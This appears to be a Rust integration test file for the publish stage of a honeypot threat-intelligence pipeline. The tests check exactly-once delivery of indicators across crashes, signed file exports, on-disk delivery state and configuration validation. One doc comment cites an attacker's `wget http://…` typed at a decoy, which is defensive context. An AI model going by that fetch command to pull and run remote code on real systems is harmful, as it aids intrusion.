/// `wget http://…` typed at a decoy is an outbound event whose source is the client. That
/// client is not one of ours, and its address is published like any other attacker's.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_client_that_has_the_decoy_connect_out_is_not_taken_for_our_own() {
    let env = support::test_env(530);
    let rx = sp::Receiver::start().await;
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let sid = support::session_id(&env);
    script.lock().insert(
        sp::event_id(3),
        vec![
            sp::indicator("ipv4", "198.18.9.1", 0.9, &[&sid]),
            sp::indicator("ipv4", "198.18.60.1", 0.9, &[&sid]),
        ],
    );
    let cfg = sp::config(
        vec![sp::webhook("feed", &rx.url(), &["indicators"], "red")],
        json!({}),
    );
    let mut h = builder(&env, &script, cfg, Services::new())
        .start()
        .await
        .unwrap();
    let inbound = |n: u64| {
        let mut ev = http(&sid, "198.18.9.1", &decoy, n as i64, n);
        ev.destination.get_or_insert_with(Default::default).ip =
            Some("198.18.60.1".parse().unwrap());
        ev
    };
    let mut out = support::readdress(
        support::sample(Dataset::Outbound),
        &sid,
        "198.18.9.1",
        &decoy,
        2,
        2,
    );
    out.network.get_or_insert_with(Default::default).direction = Some("outbound".into());
    for ev in [inbound(1), out, inbound(3)] {
        h.send_event(&ev, FARM).await.unwrap();
    }
    h.settle().await.unwrap();
    idle(&h, None, 4).await;

    assert_eq!(
        accepted_values(&h),
        BTreeSet::from([("feed".to_owned(), "198.18.9.1".to_owned())])
    );
    // The decoy's own address is still learned, from the inbound events.
    assert_eq!(refused(&h, "ipv4", "198.18.60.1"), ["own_estate"]);
    h.finish().await.unwrap();
}

// ---------------------------------------------------------------------------------------------
// Restarts: the cursor, the outbox and the delivery ledger
// ---------------------------------------------------------------------------------------------

struct Shared {
    state: MemoryStateBackend,
    events: MemoryEventStore,
    derived: MemoryDerivedStore,
    published: MemoryPublisher,
}

impl Shared {
    fn new() -> Self {
        Self {
            state: MemoryStateBackend::new(),
            events: MemoryEventStore::new(100_000),
            derived: MemoryDerivedStore::new(100_000),
            published: MemoryPublisher::new(100_000),
        }
    }

    fn apply(&self, b: HarnessBuilder) -> HarnessBuilder {
        b.state(self.state.clone()).sinks(
            self.events.clone(),
            self.derived.clone(),
            self.published.clone(),
        )
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_restart_neither_loses_nor_repeats_a_publication() {
    let env = support::test_env(510);
    // Two receivers. Killing the run does not take back a request already written to the
    // socket: run 1's, refused while the destination is down, must never be read by a receiver
    // that accepts it. So the first one stays down, and the runs after the crash send to another.
    let rx = sp::Receiver::start().await;
    let later = sp::Receiver::start().await;
    let ledger = Arc::new(MemoryDeliveryLog::new(10_000));
    let shared = Shared::new();
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let s: Vec<String> = (0..4).map(|_| support::session_id(&env)).collect();
    for (n, i) in [(1u64, 1usize), (2, 2), (3, 1), (4, 3)] {
        let ip = format!("198.18.7.{i}");
        script.lock().insert(
            sp::event_id(n),
            vec![sp::indicator("ipv4", &ip, 0.9, &[&s[i]])],
        );
    }
    let cfg_for = |url: String| {
        sp::config(
            vec![patient(sp::webhook("feed", &url, &["indicators"], "green"))],
            json!({}),
        )
    };
    let delivered_ids = || [rx.ids(), later.ids()].concat();
    let services = || Services::new().with(ledger.clone());
    // Checkpoints only when the test asks (settle, `until`), never on their own.
    let start = |url: String| {
        shared
            .apply(builder(&env, &script, cfg_for(url), services()))
            .configure(|c| {
                // Ticks and checkpoints only when the test asks: a timer tick between the
                // last checkpoint and the kill would send what the test expects unsent.
                c.checkpoint_interval_ms = 600_000;
                c.tick_interval_ms = 0;
            })
            .start()
    };
    let ledger_delivered = || -> usize {
        ledger
            .records()
            .iter()
            .filter(|r| r.outcome == Outcome::Delivered)
            .map(|r| r.items.len())
            .sum()
    };

    // Run 1: X1 delivered; X2 decided and committed, then a crash before it is sent.
    let mut h = start(rx.url()).await.unwrap();
    h.send_event(&http(&s[1], "198.18.7.1", &decoy, 1, 1), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    until(&h, None, 20, || rx.ids().len() == 1).await;
    // The destination refuses from here on: a committed X2 is submitted as soon as its
    // checkpoint commits, and the crash must come before it is delivered whatever the timing.
    rx.set_up(false);
    h.send_event(&http(&s[2], "198.18.7.2", &decoy, 2, 2), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    h.kill().await;
    assert_eq!(delivered_ids().len(), 1);

    // Run 2: X2 is sent from the restored outbox; X1 proposed again is already published.
    let mut h = start(later.url()).await.unwrap();
    until(&h, None, 20, || delivered_ids().len() == 2).await;
    h.send_event(&http(&s[1], "198.18.7.1", &decoy, 3, 3), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    // X3 is delivered and logged, then a crash before any checkpoint records the delivery
    // (ticks only, no checkpoint). A crash while the request itself is in flight is the
    // at-least-once case of the next test.
    h.send_event(&http(&s[3], "198.18.7.3", &decoy, 4, 4), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    let deadline = Instant::now() + Duration::from_secs(20);
    while ledger_delivered() < 3 {
        assert!(Instant::now() < deadline, "X3 not delivered");
        h.tick().await.unwrap();
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    h.kill().await;
    assert_eq!(delivered_ids().len(), 3);

    // Run 3: the ledger shows X3 delivered: it is not sent again.
    let h = start(later.url()).await.unwrap();
    idle(&h, None, 5).await;
    let c = counts(&delivered_ids());
    assert_eq!(c.len(), 3, "{c:?}");
    assert!(c.values().all(|n| *n == 1), "{c:?}");
    let reasons: Vec<String> = decisions(&h)
        .into_iter()
        .filter(|(_, b)| b["reason"] == "already_published")
        .map(|(_, b)| b["reason"].as_str().unwrap().to_owned())
        .collect();
    assert_eq!(reasons.len(), 1);
    assert_eq!(ledger_delivered(), 3);
    h.finish().await.unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn without_a_ledger_a_send_in_flight_at_a_crash_is_repeated_with_the_same_id() {
    let env = support::test_env(511);
    let rx = sp::Receiver::start().await;
    let shared = Shared::new();
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let sid = support::session_id(&env);
    script.lock().insert(
        sp::event_id(1),
        vec![sp::indicator("ipv4", "198.18.8.1", 0.9, &[&sid])],
    );
    let cfg = sp::config(
        vec![patient(sp::webhook(
            "feed",
            &rx.url(),
            &["indicators"],
            "green",
        ))],
        json!({}),
    );
    // No automatic checkpoint between the send and the kill: only explicit ones.
    let start = || {
        shared
            .apply(builder(&env, &script, cfg.clone(), Services::new()))
            .configure(|c| {
                // Ticks and checkpoints only when the test asks: a timer tick between the
                // last checkpoint and the kill would send what the test expects unsent.
                c.checkpoint_interval_ms = 600_000;
                c.tick_interval_ms = 0;
            })
            .start()
    };
    let mut h = start().await.unwrap();
    // Down while the message settles: a delivery then could be recorded by one of the
    // checkpoints that settling takes.
    rx.set_up(false);
    h.send_event(&http(&sid, "198.18.8.1", &decoy, 1, 1), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    rx.set_up(true);
    // Delivered, but killed before a checkpoint saw it: at-least-once, same idempotency key.
    let deadline = Instant::now() + Duration::from_secs(20);
    while rx.ids().is_empty() {
        assert!(Instant::now() < deadline, "not delivered");
        env.advance(Duration::from_millis(100));
        h.tick().await.unwrap();
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    h.kill().await;
    let h = start().await.unwrap();
    until(&h, None, 20, || rx.ids().len() == 2).await;
    let ids = rx.ids();
    assert_eq!(ids[0], ids[1]);
    h.finish().await.unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn with_the_store_ledger_a_delivery_after_the_checkpoint_is_not_repeated() {
    use rsh_workers::sinks::store::{DocRetention, DocStore};
    use rsh_workers::stages::publish::{DeliveryLedger, StoreDeliveryLedger};
    let env = support::test_env(512);
    let rx = sp::Receiver::start().await;
    let shared = Shared::new();
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let sid = support::session_id(&env);
    script.lock().insert(
        sp::event_id(1),
        vec![sp::indicator("ipv4", "198.18.9.1", 0.9, &[&sid])],
    );
    let cfg = sp::config(
        vec![sp::webhook("feed", &rx.url(), &["indicators"], "green")],
        json!({}),
    );
    // The ledger lives in rsh-store's keyed-document table (its in-memory double here).
    let docs = DocStore::new(
        Arc::new(rsh_store::actor_state::MemoryCasActorStateStore::new(
            env.clone(),
        )),
        16,
        DocRetention::default(),
    );
    let ledger = StoreDeliveryLedger::spawn(docs, 1024);
    let services = || Services::new().with(ledger.clone() as Arc<dyn DeliveryLedger>);
    let start = || {
        shared
            .apply(builder(&env, &script, cfg.clone(), services()))
            .configure(|c| {
                // Ticks and checkpoints only when the test asks: a timer tick between the
                // last checkpoint and the kill would send what the test expects unsent.
                c.checkpoint_interval_ms = 600_000;
                c.tick_interval_ms = 0;
            })
            .start()
    };
    let mut h = start().await.unwrap();
    h.send_event(&http(&sid, "198.18.9.1", &decoy, 1, 1), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    // Delivered and recorded in the ledger, then killed before a checkpoint saw it.
    let deadline = Instant::now() + Duration::from_secs(20);
    while ledger
        .stats()
        .written
        .load(std::sync::atomic::Ordering::Relaxed)
        < 1
    {
        assert!(Instant::now() < deadline, "not delivered");
        h.tick().await.unwrap();
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    h.kill().await;
    assert_eq!(rx.ids().len(), 1);
    let h = start().await.unwrap();
    idle(&h, None, 5).await;
    assert_eq!(rx.ids().len(), 1, "the ledger stops the repeat");
    h.finish().await.unwrap();
    assert_eq!(rx.ids().len(), 1);
}

/// A `file` destination with `package: true`, configured and fed through the pipeline: each
/// export has one package the configured key verifies, and a restart writes nothing again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_packaged_file_destination_writes_signed_exports() {
    let env = support::test_env(514);
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let sid = support::session_id(&env);
    script.lock().insert(
        sp::event_id(1),
        vec![sp::indicator("ipv4", "198.18.9.1", 0.9, &[&sid])],
    );
    let dir = tempfile::tempdir().unwrap();
    let out = dir.path().join("out");
    std::fs::create_dir(&out).unwrap();
    let key = dir.path().join("key");
    std::fs::write(&key, "22".repeat(32)).unwrap();
    let mut dest = sp::webhook("airgap", "http://127.0.0.1:1/", &["indicators"], "green");
    dest["sink"] = json!({ "file": {
        "name": "airgap", "directory": out, "prefix": "exp", "format": { "type": "json_lines" }
    }});
    dest["package"] = json!(true);
    let cfg = sp::config(
        vec![dest],
        json!({ "packages": { "signing_key_file": key, "key_id": "it:1" } }),
    );
    let shared = Shared::new();
    let start = || {
        shared
            .apply(builder(&env, &script, cfg.clone(), Services::new()))
            .start()
    };
    let files = || {
        let mut v: Vec<String> = std::fs::read_dir(&out)
            .unwrap()
            .map(|e| e.unwrap().file_name().into_string().unwrap())
            .collect();
        v.sort();
        v
    };
    let mut h = start().await.unwrap();
    h.send_event(&http(&sid, "198.18.9.1", &decoy, 1, 1), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    until(&h, Some(&env), 20, || delivered_keys(&h).len() == 1).await;
    h.finish().await.unwrap();
    let written = files();
    assert_eq!(written.len(), 2, "{written:?}");
    let package = written
        .iter()
        .find(|n| n.ends_with(".package.tar"))
        .expect("a package");
    let signer = rsh_publish::package::PackageSigner::from_seed(&[0x22; 32], "it:1").unwrap();
    let trusted = rsh_publish::package::PackageVerifier::new()
        .with_key("it:1", &signer.public_key())
        .unwrap();
    let tar = std::fs::read(out.join(package)).unwrap();
    let (manifest, _) = rsh_publish::package::verify_signed_package(&tar, &trusted).unwrap();
    assert!(
        manifest.files.iter().any(|f| written.contains(&f.name)),
        "the export beside it is the one signed"
    );
    let h = start().await.unwrap();
    idle(&h, Some(&env), 5).await;
    h.finish().await.unwrap();
    assert_eq!(files(), written, "nothing is exported twice");
}

/// Everything `delivery.state_dir` keeps: the delivery log stops a repeat after a crash, and
/// dead letters are still there after a restart.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn delivery_state_on_disk_outlives_a_crash() {
    let env = support::test_env(513);
    let rx = sp::Receiver::start().await;
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let sid = support::session_id(&env);
    for n in 1..=2 {
        script.lock().insert(
            sp::event_id(n),
            vec![sp::indicator(
                "ipv4",
                &format!("198.18.9.{n}"),
                0.9,
                &[&sid],
            )],
        );
    }
    let dir = tempfile::tempdir().unwrap();
    let start = |shared: &Shared| {
        let cfg = sp::config(
            vec![sp::webhook("feed", &rx.url(), &["indicators"], "green")],
            json!({ "delivery": {
                "drain_grace_ms": 2000, "resubmit_after_ms": 50, "max_resubmits": 1,
                "state_dir": dir.path(), "sync": true
            }}),
        );
        shared
            .apply(builder(&env, &script, cfg, Services::new()))
            .configure(|c| {
                c.checkpoint_interval_ms = 600_000;
                c.tick_interval_ms = 0;
            })
            .start()
    };
    let journal = dir.path().join("delivery.jsonl");
    let logged = || {
        std::fs::read_to_string(&journal)
            .unwrap_or_default()
            .lines()
            .filter(|l| l.contains("delivered"))
            .count()
    };

    let shared = Shared::new();
    let mut h = start(&shared).await.unwrap();
    h.send_event(&http(&sid, "198.18.9.1", &decoy, 1, 1), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    let deadline = Instant::now() + Duration::from_secs(20);
    while logged() < 1 {
        assert!(Instant::now() < deadline, "not delivered");
        h.tick().await.unwrap();
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    // Killed before any checkpoint saw the delivery.
    h.kill().await;
    let mut h = start(&shared).await.unwrap();
    idle(&h, None, 5).await;
    assert_eq!(rx.ids().len(), 1, "the journal stops the repeat");

    // The destination is down: the next publication ends in the dead letters.
    rx.set_up(false);
    h.send_event(&http(&sid, "198.18.9.2", &decoy, 2, 2), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    let dead = |h: &Harness| {
        h.metrics()
            .and_then(|m| m.stage_custom_gauge.get(&["publish", "dead_letters"]))
            .unwrap_or(0.0)
    };
    // One attempt and one resubmission, then the publication is given up.
    let abandoned = |h: &Harness| {
        decisions(h)
            .iter()
            .any(|(_, b)| b["decision"] == "abandoned")
    };
    // The delivery engine reports an outcome just before it stores the dead letter. It holds
    // an item once per destination: the resubmission's letter replaces the first one.
    until(&h, Some(&env), 20, || abandoned(&h) && dead(&h) >= 1.0).await;
    assert_eq!(dead(&h), 1.0);
    let attempts = rx.attempts();
    assert_eq!(
        attempts, 5,
        "the delivery, then two submissions of two attempts"
    );
    h.finish().await.unwrap();
    let h = start(&shared).await.unwrap();
    idle(&h, Some(&env), 5).await;
    assert_eq!(dead(&h), 1.0, "dead letters are kept");
    assert_eq!(rx.attempts(), attempts, "an abandoned publication stays so");
    assert_eq!(rx.ids().len(), 1, "nothing was sent twice");
    h.finish().await.unwrap();
}

// ---------------------------------------------------------------------------------------------
// Redelivery after kills (pattern of tests/resilience.rs)
// ---------------------------------------------------------------------------------------------

fn workload(env: &TestEnv, script: &sp::Script, sessions: usize) -> Vec<Vec<u8>> {
    let decoy = support::decoy_id(env);
    let mut out = Vec::new();
    let mut n = 0u64;
    for i in 0..sessions {
        let sid = support::session_id(env);
        let ip = format!("198.18.{}.{}", 10 + i / 200, 1 + i % 200);
        for j in 0..2 {
            n += 1;
            script.lock().insert(
                sp::event_id(n),
                vec![sp::indicator("ipv4", &ip, 0.9, &[&sid])],
            );
            let ev = http(&sid, &ip, &decoy, (i * 3 + j) as i64, n);
            out.push(serde_json::to_vec(&ev).unwrap());
        }
    }
    out
}

fn stream(name: &str, subjects: &[&str]) -> StreamSpec {
    StreamSpec {
        name: name.into(),
        subjects: subjects.iter().map(|s| (*s).to_owned()).collect(),
        max_age_secs: 0,
        max_bytes: 0,
        max_messages: 0,
        max_message_bytes: 0,
        replicas: 1,
        duplicate_window_secs: 120,
        storage: StorageKind::Memory,
    }
}

async fn loaded_bus(msgs: &[Vec<u8>]) -> (Arc<MemoryBus>, Arc<TestEnv>) {
    let benv = Arc::new(TestEnv::new(TEST_START_UNIX_SECS, 99));
    let bus = Arc::new(MemoryBus::new(benv.clone(), Telemetry::default()));
    bus.provision(&Topology {
        streams: vec![
            stream("EVENTS", &["rsh.farm.>"]),
            stream("QUARANTINE", &["rsh.dlq.>"]),
        ],
        consumers: vec![ConsumerSpec {
            stream: "EVENTS".into(),
            name: "ingest".into(),
            filter_subjects: vec![],
            ack_wait_ms: 30_000,
            max_deliveries: 50,
            dead_letter_subject: Some("rsh.dlq.ingest".into()),
            max_ack_pending: 100_000,
        }],
        ..Default::default()
    })
    .await
    .unwrap();
    for (i, p) in msgs.iter().enumerate() {
        bus.publish(
            OutboundMessage::new("rsh.farm.events", p.clone())
                .producer_id(FARM)
                .schema_version("1")
                .idempotency_key(format!("m{i}")),
        )
        .await
        .unwrap();
    }
    (bus, benv)
}

#[derive(Clone)]
struct Stores {
    events: MemoryEventStore,
    derived: MemoryDerivedStore,
    published: MemoryPublisher,
    state: MemoryStateBackend,
}

impl Stores {
    fn new() -> Self {
        Self {
            events: MemoryEventStore::new(1_000_000),
            derived: MemoryDerivedStore::new(1_000_000),
            published: MemoryPublisher::new(1_000_000),
            state: MemoryStateBackend::new(),
        }
    }
}

async fn start_bus(
    bus: &Arc<MemoryBus>,
    stores: &Stores,
    batch: usize,
    script: &sp::Script,
    cfg: &Value,
    ledger: &Arc<MemoryDeliveryLog>,
) -> Pipeline {
    let consumer = bus.bind_consumer("EVENTS", "ingest").await.unwrap();
    let env: Arc<dyn Env> = Arc::new(TestEnv::new(TEST_START_UNIX_SECS + 60, 5));
    PipelineBuilder::new(env)
        .registry(sp::registry(script.clone()))
        .stage_config("publish", cfg.clone())
        .services(Services::new().with(ledger.clone()))
        .config(PipelineConfig {
            lanes: 4,
            tick_interval_ms: 10,
            checkpoint_interval_ms: 15,
            fetch_wait_ms: 5,
            fetch_batch: batch,
            ..PipelineConfig::default()
        })
        .state(Arc::new(stores.state.clone()))
        .sinks(Sinks {
            events: Some(Arc::new(stores.events.clone())),
            derived: Some(Arc::new(stores.derived.clone())),
            publisher: Some(Arc::new(stores.published.clone())),
        })
        .start(Box::new(BusSource::new(vec![consumer])))
        .await
        .unwrap()
}

async fn complete(p: Pipeline, stores: &Stores, n: usize, rx: &sp::Receiver, accepted: usize) {
    let deadline = Instant::now() + Duration::from_secs(60);
    loop {
        let s = p.status();
        let delivered: BTreeSet<String> = rx.ids().into_iter().collect();
        if stores.events.len() >= n && s.in_flight == 0 && delivered.len() >= accepted {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "not complete: {s:?}, delivered {}",
            delivered.len()
        );
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    p.checkpoint().await.unwrap();
    p.drain(Duration::from_secs(30)).await.unwrap();
}

/// Publication decisions, without delivery outcomes (those depend on timing).
fn decision_records(d: &MemoryDerivedStore) -> BTreeMap<String, String> {
    d.by_key()
        .into_iter()
        .filter(|(k, _)| !k.ends_with(":delivered") && !k.ends_with(":abandoned"))
        .map(|(k, v)| (k, serde_json::to_string(&v).unwrap()))
        .collect()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn redelivery_after_kills_gives_the_same_decisions_and_no_lost_publication() {
    let env = support::test_env(512);
    let script = sp::script();
    let sessions = 30;
    let msgs = workload(&env, &script, sessions);
    let n = msgs.len();

    let rx = sp::Receiver::start().await;
    let cfg = sp::config(
        vec![sp::webhook("feed", &rx.url(), &["indicators"], "green")],
        json!({}),
    );
    let (bus, _) = loaded_bus(&msgs).await;
    let reference = Stores::new();
    let ledger = Arc::new(MemoryDeliveryLog::new(100_000));
    let p = start_bus(&bus, &reference, 64, &script, &cfg, &ledger).await;
    complete(p, &reference, n, &rx, sessions).await;
    assert_eq!(reference.derived.conflicts(), 0);
    let want = decision_records(&reference.derived);
    let accepted_ids: BTreeSet<String> = rx.ids().into_iter().collect();
    assert_eq!(accepted_ids.len(), sessions);
    assert_eq!(counts(&rx.ids()).values().max(), Some(&1));

    let mut seed: u64 = 0x5eed;
    let mut next = |m: u64| {
        seed = seed
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        (seed >> 33) % m
    };
    for round in 0..3 {
        let rx = sp::Receiver::start().await;
        let cfg = sp::config(
            vec![sp::webhook("feed", &rx.url(), &["indicators"], "green")],
            json!({}),
        );
        let ledger = Arc::new(MemoryDeliveryLog::new(100_000));
        let (bus, benv) = loaded_bus(&msgs).await;
        let run = Stores::new();
        let kills = 1 + next(3);
        for _ in 0..kills {
            let batch = 1 + next(16) as usize;
            let p = start_bus(&bus, &run, batch, &script, &cfg, &ledger).await;
            let target = run.events.len() + 1 + next((n / 3) as u64) as usize;
            let deadline = Instant::now() + Duration::from_secs(30);
            while run.events.len() < target.min(n) && Instant::now() < deadline {
                tokio::time::sleep(Duration::from_millis(1)).await;
            }
            if next(2) == 0 {
                tokio::time::sleep(Duration::from_millis(next(20))).await;
            }
            p.kill().await;
            benv.advance(Duration::from_secs(31));
        }
        let p = start_bus(&bus, &run, 1 + next(16) as usize, &script, &cfg, &ledger).await;
        complete(p, &run, n, &rx, sessions).await;

        assert_eq!(
            run.derived.conflicts(),
            0,
            "round {round}: same key, different record"
        );
        assert_eq!(
            decision_records(&run.derived),
            want,
            "round {round}: decisions"
        );
        let got: BTreeSet<String> = rx.ids().into_iter().collect();
        assert_eq!(
            got, accepted_ids,
            "round {round}: every publication delivered"
        );
        // One item per batch: a kill can catch at most one send in flight per destination.
        let dups: usize = counts(&rx.ids()).values().map(|c| c - 1).sum();
        assert!(
            dups as u64 <= kills,
            "round {round}: {dups} repeats for {kills} kills"
        );
    }
}

// ---------------------------------------------------------------------------------------------
// Configuration
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn registration_rejects_bad_configuration() {
    let url = "http://127.0.0.1:9/hook";
    let ok = sp::webhook("feed", url, &["indicators"], "green");
    let with = |f: &dyn Fn(&mut Value)| {
        let mut d = ok.clone();
        f(&mut d);
        sp::config(vec![d], json!({}))
    };
    let bad = vec![
        json!({ "nope": 1 }),
        sp::config(vec![ok.clone(), ok.clone()], json!({})), // duplicate name
        with(&|d| d["items"] = json!([])),
        with(&|d| {
            d.as_object_mut()
                .unwrap()
                .remove("feed")
                .map(|_| ())
                .unwrap_or(())
        }),
        with(&|d| d["sink"]["webhook"]["name"] = json!("Bad Name")),
        with(&|d| d["sink"]["webhook"]["url_policy"] = json!({})), // http refused by default
        with(&|d| d["max_tlp"] = json!("purple")),
        with(&|d| d["rate"] = json!({ "max_items": 0 })),
        with(&|d| d["feed"]["kinds"] = json!([])),
        with(&|d| d["lane"]["unknown"] = json!(1)),
        with(&|d| d["extra"] = json!(1)),
        sp::config(
            vec![ok.clone()],
            json!({ "policy": { "indicator_exposures": ["internal"] } }),
        ),
        sp::config(
            vec![ok.clone()],
            json!({ "policy": { "min_confidence": 2.0 } }),
        ),
        sp::config(
            vec![ok.clone()],
            json!({ "policy": { "deny": { "substrings": ["ab"] } } }),
        ),
        sp::config(vec![ok.clone()], json!({ "own": { "identifiers": ["x"] } })),
        sp::config(
            vec![ok.clone()],
            json!({ "own": { "domains": ["not a domain"] } }),
        ),
        sp::config(vec![ok.clone()], json!({ "limits": { "max_outbox": 0 } })),
        sp::config(vec![ok.clone()], json!({ "secret_env_prefix": "lower" })),
        sp::config(
            vec![ok.clone()],
            json!({ "honeytokens": { "keyring_file": "/nonexistent" } }),
        ),
        sp::config(
            vec![json!({
                "sink": { "file": { "name": "export", "directory": "/nonexistent/dir",
                                     "prefix": "x", "format": { "type": "json_lines" } } },
                "items": ["alerts"], "max_tlp": "red"
            })],
            json!({}),
        ),
    ];
    for cfg in bad {
        let env = support::test_env(513);
        let b = builder(&env, &sp::script(), cfg.clone(), Services::new());
        let err = b.pipeline_builder().check().err();
        assert!(err.is_some(), "accepted: {cfg}");
        assert!(err.unwrap().to_string().contains("publish"), "{cfg}");
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_check_connects_to_nothing() {
    let rx = sp::Receiver::start().await;
    let env = support::test_env(514);
    let cfg = sp::config(
        vec![sp::webhook(
            "feed",
            &rx.url(),
            &["indicators", "alerts"],
            "amber",
        )],
        json!({}),
    );
    let b = builder(&env, &sp::script(), cfg, Services::new());
    let plan = b.pipeline_builder().check().unwrap();
    assert!(plan.stage_names().contains(&"publish"));
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert_eq!(rx.attempts(), 0);
}

#[test]
fn illustrative_fixture_is_a_valid_configuration() {
    let text = std::fs::read_to_string(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/tests/fixtures/stage-publish/illustrative-publish-stage.yaml"
    ))
    .unwrap();
    assert!(text.starts_with("# UNVERIFIED — not captured from a reference system"));
    let cfg: Value = serde_yaml_ng::from_str(&text).unwrap();
    let env: Arc<dyn Env> = Arc::new(TestEnv::default());
    let b = Harness::builder().env(env).stage_config("publish", cfg);
    b.pipeline_builder().check().unwrap();
}
